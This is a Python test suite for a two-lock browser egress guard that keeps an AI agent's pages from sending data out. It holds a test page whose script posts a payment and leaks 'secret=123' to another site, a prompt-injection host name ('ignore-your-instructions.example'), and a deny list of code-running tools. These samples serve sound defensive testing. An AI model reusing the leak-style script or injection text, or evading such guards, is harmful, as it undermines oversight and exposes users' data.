"""Tests for the two locks: door/tickets.py, door/outlet.py and door/door.py.

Grouped so each group says what it is defending:

  tickets       one release, one way out, and not forever
  lock two      what lock one never released does not leave this computer
  tunnels       https is judged by host and port, because that is all there is
  both locks    a real Chrome, a real page, and what the servers really got
  arming        a target lock one cannot watch is not allowed to run
  the switches  die_with_guard and hold_seconds need DOOR_TESTING=1

Async work is wrapped in anyio.run inside a plain test rather than relying on a
pytest async plugin, the same way tests/test_gate.py does it.
"""

from __future__ import annotations

import json
import socket
from pathlib import Path

import anyio
import httpx2 as httpx
import pytest
import yaml

from door.door import HELD_KEPT, CdpError, Door, door_for, held_summary
from door.outlet import Held, Outlet
from door.tickets import Tickets
from proxy.audit_log import verify_chain
from tests.door_support import (
    Counter,
    counting_server,
    door_config,
    live_task,
    tcp_echo_server,
    without_the_port,
)

REPO = Path(__file__).resolve().parent.parent


# ---------------------------------------------------------------------------
# tickets
# ---------------------------------------------------------------------------


def test_a_ticket_is_spent_once():
    tickets = Tickets()
    tickets.mint("GET", "http://x/p")
    assert tickets.spend("GET", "http://x/p")
    assert not tickets.spend("GET", "http://x/p")


def test_a_ticket_is_for_this_method_and_this_address_only():
    tickets = Tickets()
    tickets.mint("GET", "http://x/p")
    assert not tickets.spend("POST", "http://x/p")
    assert not tickets.spend("GET", "http://x/q")
    assert tickets.spend("get", "http://x/p"), "the method is compared without case"


def test_the_fragment_is_not_part_of_the_key():
    tickets = Tickets()
    tickets.mint("GET", "http://x/p#here")
    assert tickets.spend("GET", "http://x/p")


def test_the_user_part_is_not_part_of_the_key():
    """Chrome strips it before lock two, so the key must strip it too.

    Without this, lock one releases http://user:pw@site/ok, Chrome asks lock
    two for http://site/ok, no ticket matches, and an allowed read lands the
    agent on a Chrome error page.
    """
    tickets = Tickets()
    tickets.mint("GET", "http://user:pw@x/p")
    assert tickets.spend("GET", "http://x/p")


def test_two_releases_of_the_same_address_are_two_tickets():
    tickets = Tickets()
    tickets.mint("GET", "http://x/p")
    tickets.mint("GET", "http://x/p")
    assert tickets.spend("GET", "http://x/p")
    assert tickets.spend("GET", "http://x/p")
    assert not tickets.spend("GET", "http://x/p")


def test_an_unused_ticket_for_something_that_sends_dies_after_ten_seconds():
    clock = [1000.0]
    tickets = Tickets(10.0, lambda: clock[0])
    tickets.mint("POST", "http://x/p")
    clock[0] += 9.9
    assert tickets.waiting() == 1
    clock[0] += 0.2
    assert tickets.waiting() == 0
    assert not tickets.spend("POST", "http://x/p")


def test_a_ticket_for_a_read_lives_long_enough_for_the_browser_s_queue():
    """Measured: lock one releases every request a page asks for as soon as it
    asks, and Chrome then queues all but six of them. A page of 20 pictures of 6
    seconds had one ticket wait 11.9 seconds against a life of 10, and 8 of the 20
    - pic12 to pic19 - were refused as "lock one never released it", which is not
    what happened."""
    clock = [1000.0]
    tickets = Tickets(10.0, lambda: clock[0], read_seconds=120.0)
    tickets.mint("GET", "http://x/p")
    clock[0] += 119.0
    assert tickets.waiting() == 1
    assert tickets.spend("GET", "http://x/p")


def test_a_read_that_waited_too_long_is_told_it_ran_out_and_not_blamed_on_lock_one():
    """Two different things, and only one of them is the page's doing."""
    clock = [1000.0]
    tickets = Tickets(10.0, lambda: clock[0], read_seconds=120.0)
    tickets.mint("GET", "http://x/p")
    assert not tickets.ran_out("GET", "http://x/p")
    clock[0] += 121.0
    assert not tickets.spend("GET", "http://x/p")
    assert tickets.ran_out("GET", "http://x/p")
    # And something that was never released is not confused with it.
    assert not tickets.ran_out("GET", "http://x/never-asked")


def test_the_line_for_the_agent_lists_five_and_counts_the_rest():
    held = [Held(method="GET", site=f"http://x:{port}", reason="other site") for port in range(9)]
    line = held_summary(held)
    assert line.startswith("the door held 9 request(s):")
    assert line.count("other site") == 5
    assert "and 4 more" in line


def test_no_held_requests_is_no_line():
    assert held_summary([]) == ""


# ---------------------------------------------------------------------------
# lock two
# ---------------------------------------------------------------------------


def _outlet_scenario(lab, work, *, sites=None):
    """Run one coroutine against a live outlet, with a real task lock behind it."""
    live_task(lab, sites if sites is not None else ["http://127.0.0.1:1"])
    door = Door(door_config(lab))
    # The same certificates a real door gives its outlet in start(). Without
    # them an outlet refuses every tunnel, which is not the shape under test.
    from door.keys import Certificates, door_tls_key
    from proxy.task_lock import DOOR_TLS_KEY_NAME, guard_home

    certificates = Certificates(door_tls_key(), guard_home() / DOOR_TLS_KEY_NAME)
    door.outlet.certificates = certificates
    results: dict = {}

    async def scenario():
        port = await door.outlet.start()
        try:
            await work(door, port, results)
        finally:
            await door.outlet.close()

    try:
        anyio.run(scenario)
    finally:
        certificates.close()
    return results, door


def test_a_request_lock_one_never_released_is_refused(lab):
    counter = Counter()
    server, good = counting_server(counter, "good")

    async def work(door, port, results):
        def get():
            with httpx.Client(proxy=f"http://127.0.0.1:{port}", timeout=10) as client:
                return client.get(good + "/ok")

        results["refused"] = (await anyio.to_thread.run_sync(get)).status_code
        door.tickets.mint("GET", good + "/ok")
        results["released"] = (await anyio.to_thread.run_sync(get)).status_code
        results["spent"] = (await anyio.to_thread.run_sync(get)).status_code

    try:
        results, door = _outlet_scenario(lab, work, sites=[good])
    finally:
        server.shutdown()

    assert results["refused"] == 403
    assert results["released"] == 200
    assert results["spent"] == 403
    # Only the one released request ever reached the server.
    assert counter.by_tag("good") == [("good", "GET", "/ok")]
    assert [one.reason for one in door.held] == [
        "lock one never released it",
        "lock one never released it",
    ]


def test_lock_two_writes_the_refusal_down(lab):
    counter = Counter()
    server, good = counting_server(counter, "good")

    async def work(door, port, results):
        def get():
            with httpx.Client(proxy=f"http://127.0.0.1:{port}", timeout=10) as client:
                # Not hex: every line of the log carries two 64-character
                # hashes, and "abc" turned up inside one of them as "babc4" -
                # about once in a hundred runs.
                return client.get(good + "/p?token=zz-not-hex-zz")

        await anyio.to_thread.run_sync(get)

    try:
        results, door = _outlet_scenario(lab, work, sites=[good])
    finally:
        server.shutdown()

    lines = [json.loads(line) for line in (lab.root / "door.jsonl").read_text().splitlines()]
    # Not "exactly one line": an http client may open a second connection and
    # be refused twice, which is the right answer and not this test's claim.
    assert lines and {line["lock"] for line in lines} == {"two"}
    assert [line for line in lines if line["address"].endswith("/p?token=")]
    assert "zz-not-hex-zz" not in (lab.root / "door.jsonl").read_text()
    assert verify_chain(lab.root / "door.jsonl")[0] is True


# ---------------------------------------------------------------------------
# tunnels
# ---------------------------------------------------------------------------


def _connect(port: int, target: str, payload: bytes = b"") -> tuple[bytes, bytes]:
    """Speak CONNECT to the outlet by hand and report what came back."""
    with socket.create_connection(("127.0.0.1", port), timeout=10) as client:
        client.sendall(
            f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n\r\n".encode("ascii")
        )
        answer = client.recv(4096)
        echoed = b""
        if payload and b" 200 " in answer:
            client.sendall(payload)
            echoed = client.recv(4096)
        return answer, echoed


def test_a_tunnel_to_a_site_of_the_task_is_opened_and_then_read(lab):
    """It used to be piped. Lock two is the end of it now.

    The CONNECT is still answered, because the site is one the task names - but
    what comes down the tunnel has to be TLS, and raw bytes are not echoed back
    to anyone. That is the whole of the change: a tunnel to an allowed site is
    opened and then read, not opened and then trusted.
    """
    listener, echo_port = tcp_echo_server()
    site = f"https://127.0.0.1:{echo_port}"

    async def work(door, port, results):
        results["answer"], results["echoed"] = await anyio.to_thread.run_sync(
            _connect, port, f"127.0.0.1:{echo_port}", b"hello"
        )

    try:
        results, door = _outlet_scenario(lab, work, sites=[site])
    finally:
        listener.close()

    assert b" 200 " in results["answer"], results["answer"]
    assert results["echoed"] == b"", "raw bytes were piped through"
    assert [one.reason for one in door.held] == [
        "what came down the tunnel was not TLS"
    ], door.held


def test_a_tunnel_to_another_site_is_refused(lab):
    listener, echo_port = tcp_echo_server()

    async def work(door, port, results):
        results["answer"], _ = await anyio.to_thread.run_sync(
            _connect, port, f"127.0.0.1:{echo_port}", b"hello"
        )

    try:
        results, door = _outlet_scenario(lab, work, sites=["https://example.com:443"])
    finally:
        listener.close()

    assert b" 403 " in results["answer"]
    assert [one.reason for one in door.held] == ["other site"]


def test_a_tunnel_to_the_approval_port_is_refused_even_when_the_lock_names_it(lab):
    async def work(door, port, results):
        results["answer"], _ = await anyio.to_thread.run_sync(
            _connect, port, "127.0.0.1:8700"
        )

    results, door = _outlet_scenario(lab, work, sites=["https://127.0.0.1:8700"])
    assert b" 403 " in results["answer"]
    assert door.held[0].reason == "the approval page port 8700"


def test_a_tunnel_is_refused_while_the_task_lock_is_broken(lab):
    listener, echo_port = tcp_echo_server()
    site = f"https://127.0.0.1:{echo_port}"

    async def work(door, port, results):
        # The lock is good when the outlet starts and gone when CONNECT arrives:
        # every request reads it again, so this one must be refused.
        lab.task_path.unlink()
        results["answer"], _ = await anyio.to_thread.run_sync(
            _connect, port, f"127.0.0.1:{echo_port}"
        )

    try:
        results, door = _outlet_scenario(lab, work, sites=[site])
    finally:
        listener.close()

    assert b" 403 " in results["answer"]
    assert door.held[0].reason.startswith("task lock:")


# ---------------------------------------------------------------------------
# both locks, with a real browser
# ---------------------------------------------------------------------------


PAGE = """<!doctype html><html><head><title>t</title></head><body>
<p id="r">nothing yet</p>
<script>
  fetch('/ok');
  fetch('/pay', {method: 'POST', body: 'amount=499'});
  new Image().src = 'OTHER/pic?secret=123';
</script>
</body></html>"""


def test_a_real_page_gets_its_reads_and_nothing_else(lab):
    counter = Counter()
    other_server, other = counting_server(counter, "other")
    pages = {"/": PAGE.replace("OTHER", other).encode("utf-8")}
    good_server, good = counting_server(counter, "good", pages)
    live_task(lab, [good])

    results: dict = {}

    async def scenario():
        async with door_for(door_config(lab)) as door:
            results["error"] = door.error
            if door.error:
                return
            door.start_call()
            await _navigate(door, good + "/")
            await anyio.sleep(2.5)
            results["held"] = door.end_call()

    try:
        anyio.run(scenario)
    finally:
        good_server.shutdown()
        other_server.shutdown()

    assert results["error"] is None
    assert counter.by_tag("other") == [], "something reached the other site"
    paths = {hit[2] for hit in counter.by_tag("good")}
    assert "/" in paths and "/ok" in paths
    assert "/pay" not in paths, "the payment reached the server"

    reasons = {one.reason for one in results["held"]}
    assert "sends data" in reasons
    assert "other site" in reasons

    lines = [json.loads(line) for line in (lab.root / "door.jsonl").read_text().splitlines()]
    addresses = [line["address"] for line in lines]
    # The path and query only: a free port of 44991 would put "499" into every
    # address here and 41239 would put "123" there.
    assert not [
        one
        for one in addresses
        if "499" in without_the_port(one) or "123" in without_the_port(one)
    ], "a value reached the log"
    assert f"{other}/pic?secret=" in addresses, "the name is kept, the value is not"
    assert verify_chain(lab.root / "door.jsonl")[0] is True


async def _navigate(door, url: str) -> None:
    """Drive the door's own Chrome from a second CDP client, as an agent would."""
    from websockets.asyncio.client import connect

    async with connect(door.browser.websocket_url, max_size=None, ping_interval=None) as socket_:
        counter = [0]

        async def send(method, params=None, session=None):
            counter[0] += 1
            message = {"id": counter[0], "method": method, "params": params or {}}
            if session:
                message["sessionId"] = session
            await socket_.send(json.dumps(message))
            while True:
                reply = json.loads(await socket_.recv())
                if reply.get("id") == counter[0]:
                    return reply.get("result", {})

        targets = (await send("Target.getTargets"))["targetInfos"]
        page = next(one for one in targets if one["type"] == "page")
        session = (
            await send("Target.attachToTarget", {"targetId": page["targetId"], "flatten": True})
        )["sessionId"]
        await send("Page.navigate", {"url": url}, session)


# ---------------------------------------------------------------------------
# arming a target
# ---------------------------------------------------------------------------


def _arm_with_a_broken_fetch(lab, kind: str) -> tuple[list[str], list]:
    """Run Door._arm against a Chrome that refuses Fetch.enable."""
    live_task(lab, ["http://127.0.0.1:1"])
    door = Door(door_config(lab))
    sent: list[str] = []

    async def pretend_to_send(method, params=None, session_id=None):
        sent.append(method)
        if method == "Fetch.enable":
            raise CdpError("'Fetch.enable' wasn't found")
        return {}

    door._send = pretend_to_send

    async def scenario():
        await door._arm(
            {
                "sessionId": "s1",
                "waitingForDebugger": True,
                "targetInfo": {"type": kind, "url": "http://other.example/x"},
            }
        )

    anyio.run(scenario)
    return sent, door.held


def test_a_target_lock_one_cannot_watch_is_never_released(lab):
    """Better a hung tab than a tab making requests nobody pauses."""
    sent, held = _arm_with_a_broken_fetch(lab, "iframe")
    assert "Runtime.runIfWaitingForDebugger" not in sent
    assert [one.reason for one in held] == [
        "lock one cannot watch this iframe, so it was left paused"
    ]


def test_a_worker_that_refuses_fetch_is_still_released(lab):
    """Only workers refuse it, and their requests pause through their page."""
    sent, held = _arm_with_a_broken_fetch(lab, "worker")
    assert "Runtime.runIfWaitingForDebugger" in sent
    assert held == []


# ---------------------------------------------------------------------------
# breaking
# ---------------------------------------------------------------------------


def _alive(pid: int) -> bool:
    import os

    try:
        os.kill(pid, 0)
    except (ProcessLookupError, PermissionError):
        return False
    return True


def test_a_broken_door_takes_the_browser_and_the_outlet_with_it(lab):
    """Setting the error only stops the next call. A page is already running.

    Measured on another computer: with lock one's connection closed, a page
    that was already open sent POST /pay and it arrived, because the browser
    was still running and lock two was still listening.
    """
    live_task(lab, ["http://127.0.0.1:1"])
    results: dict = {}

    async def scenario():
        async with door_for(door_config(lab)) as door:
            assert not door.error, door.error
            results["pid"] = door.browser.process.pid
            results["port"] = door.outlet.port

            door._break("closed by hand, the way a dropped CDP socket does it")

            results["chrome_alive"] = _alive(results["pid"])
            try:
                with socket.create_connection(("127.0.0.1", results["port"]), timeout=2):
                    results["outlet"] = "still open"
            except OSError:
                results["outlet"] = "refused"

    anyio.run(scenario)

    assert results["chrome_alive"] is False, "the browser outlived the door"
    assert results["outlet"] == "refused", "lock two was still a way out"


def test_the_door_keeps_a_count_and_the_last_hundred_held_requests(lab):
    """A page can hold thousands. The log takes them; memory must not."""
    live_task(lab, ["http://127.0.0.1:1"])
    door = Door(door_config(lab))
    for index in range(250):
        door._write_held("POST", f"http://other.example/{index}", "http://other.example:80",
                         "other site", "one")
    assert door.held_count == 250
    assert len(door.held) == HELD_KEPT
    # The last ones, not the first: what just happened is what is worth seeing.
    assert door.held[-1].reason == "other site"


def test_the_agent_is_not_told_a_host_name_the_page_chose(lab):
    """A page can put its instructions in a host name. The log keeps it.

    http://ignore-your-instructions.example is a perfectly good host name, and
    naming it in the agent's answer would read it straight into the context the
    door is supposed to be protecting.
    """
    good = "http://127.0.0.1:8099"
    live_task(lab, [good])
    door = Door(door_config(lab))

    door._write_held(
        "GET",
        "http://ignore-your-instructions.example/x",
        "http://ignore-your-instructions.example:80",
        "other site",
        "one",
    )
    door._write_held("POST", good + "/pay", good, "sends data", "one")

    assert door.held[0].site == "another site"
    assert held_summary(door.held[:1]) == (
        "the door held 1 request(s): GET another site (other site)"
    )
    # A site of the task is named: the agent is working on it.
    assert door.held[1].site == good

    # And the log still has the address, so a person can see what it was.
    lines = [json.loads(line) for line in (lab.root / "door.jsonl").read_text().splitlines()]
    assert lines[0]["address"] == "http://ignore-your-instructions.example/x"


# ---------------------------------------------------------------------------
# the two switches
# ---------------------------------------------------------------------------


def test_the_test_only_switches_are_ignored_in_a_real_run(lab, monkeypatch, capsys):
    """Each one is a way out of the door, so a config alone may not have them."""
    live_task(lab, ["http://127.0.0.1:1"])
    monkeypatch.delenv("DOOR_TESTING", raising=False)

    door = Door(door_config(lab, browser={"die_with_guard": False, "hold_seconds": 60}))

    assert door.die_with_guard is True
    assert door.hold_seconds == 0
    assert "DOOR_TESTING=1" in capsys.readouterr().err


def test_door_testing_lets_the_switches_through(lab, monkeypatch):
    live_task(lab, ["http://127.0.0.1:1"])
    monkeypatch.setenv("DOOR_TESTING", "1")

    door = Door(door_config(lab, browser={"die_with_guard": False, "hold_seconds": 60}))

    assert door.die_with_guard is False
    assert door.hold_seconds == 60


def test_a_plain_config_is_not_warned_about(lab, monkeypatch, capsys):
    live_task(lab, ["http://127.0.0.1:1"])
    monkeypatch.delenv("DOOR_TESTING", raising=False)

    door = Door(door_config(lab))

    assert door.die_with_guard is True
    assert "DOOR_TESTING" not in capsys.readouterr().err


def test_the_shipped_browser_config_asks_for_neither(lab):
    shipped = yaml.safe_load(
        (REPO / "config" / "browser_proxy_config.yaml").read_text(encoding="utf-8")
    )
    browser = shipped.get("browser") or {}
    assert "die_with_guard" not in browser
    assert "hold_seconds" not in browser


def test_the_shipped_policy_allows_none_of_the_three_dangerous_tools():
    """A tool that fetches by itself is outside the browser, so outside the door.

    browser_run_code - browser_run_code_unsafe in @playwright/mcp 0.0.88 - runs
    its code with Node's vm module inside the tool's own process. Lock one
    pauses what a browser asks for, and that tool asks the browser for nothing.
    """
    shipped = yaml.safe_load((REPO / "config" / "policy.yaml").read_text(encoding="utf-8"))
    forbidden = {
        "browser_run_code",
        "browser_run_code_unsafe",
        "browser_install",
        "browser_file_upload",
    }
    for name, settings in (shipped.get("agents") or {}).items():
        allowed = set(settings.get("allowed_tools") or [])
        assert not (allowed & forbidden), f"{name} is allowed {sorted(allowed & forbidden)}"


def test_a_log_search_for_a_short_value_looks_past_the_port():
    """Two tests have now failed on a value no page sent.

    One searched a whole log line for "abc" and found it inside a 64-character
    hash, as "babc4", about once in a hundred runs. Others searched an address
    for "123" or "499", which a free port supplies on its own - 41239 and 44991.
    """
    from tests.door_support import without_the_port

    assert without_the_port("http://127.0.0.1:41239/pay") == "/pay"
    assert "123" not in without_the_port("http://127.0.0.1:41239/pay")
    assert "499" not in without_the_port("https://localhost:44991/ok")
    # And a value that really is in the path or the query is still found.
    assert "499" in without_the_port("http://127.0.0.1:41239/pay?amount=499")
    assert "123" in without_the_port("http://127.0.0.1:8099/pic?secret=123")
    # An address with no path at all has nothing to search.
    assert without_the_port("https://127.0.0.1:443") == ""
